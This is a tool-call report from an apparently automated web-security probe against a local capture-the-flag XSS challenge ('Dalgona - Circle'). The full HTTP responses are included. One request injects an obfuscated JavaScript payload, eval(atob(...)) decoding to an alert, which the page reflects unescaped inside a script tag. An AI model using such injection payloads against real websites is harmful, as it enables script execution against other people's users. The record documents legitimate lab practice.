# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-5
- **Identifier**: flag_probe_obfuscate_and_endpo
- **Call ID**: 3IxVDuEgjc0MXkiYJ5CRRnGDrDh

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32833
concurrent: 5
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%3B%20eval(atob(%27YWxlcnQoJ1hTUycp%27))%3B//
    /submit
    /report
    /check
    /robot
    /bot
    /page?name=test
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 7
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/7] /robot -> Status: 404, Size: 232 bytes
[info] [3/7] /report -> Status: 404, Size: 232 bytes
[info] [4/7] /check -> Status: 404, Size: 232 bytes
[info] [2/7] /submit -> Status: 404, Size: 232 bytes
[info] [6/7] /bot -> Status: 404, Size: 232 bytes
[info] [1/7] /page?name=%22%3B%20eval(atob(%27YWxlcnQoJ1hTUycp%27))%3B// -> Status: 200, Size: 1030 bytes
[info] [7/7] /page?name=test -> Status: 200, Size: 998 bytes
[info] === Batch Request Summary ===
[info] Total: 7, Success: 7, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3716084997.txt
[info] === Batch HTTP Request Results ===
Total Requests: 7
Successful: 7
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /robot
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 06 Sep 2026 14:48:10 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #3 ---
Path: /report
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 06 Sep 2026 14:48:10 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #4 ---
Path: /check
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 06 Sep 2026 14:48:10 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #2 ---
Path: /submit
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 06 Sep 2026 14:48:10 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #6 ---
Path: /bot
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 06 Sep 2026 14:48:10 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #1 ---
Path: /page?name=%22%3B%20eval(atob(%27YWxlcnQoJ1hTUycp%27))%3B//
Status: 200
Size: 1030 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 06 Sep 2026 14:48:10 GMT
Content-Length: 1030


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss6.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text"><script> var name = ""; eval(atob('YWxlcnQoJ1hTUycp'));//"; document.write('Hello ' + name); </script></div>
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


--- Request #7 ---
Path: /page?name=test
Status: 200
Size: 998 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 06 Sep 2026 14:48:10 GMT
Content-Length: 998


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss6.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text"><script> var name = "test"; document.write('Hello ' + name); </script></div>
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /robot                                             404      232       
[info] 3      /report                                            404      232       
[info] 4      /check                                             404      232       
[info] 2      /submit                                            404      232       
[info] 6      /bot                                               404      232       
[info] 1      /page?name=%22%3B%20eval(atob(%27YWxlcnQoJ1hT...   200      1030      
[info] 7      /page?name=test                                    200      998       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
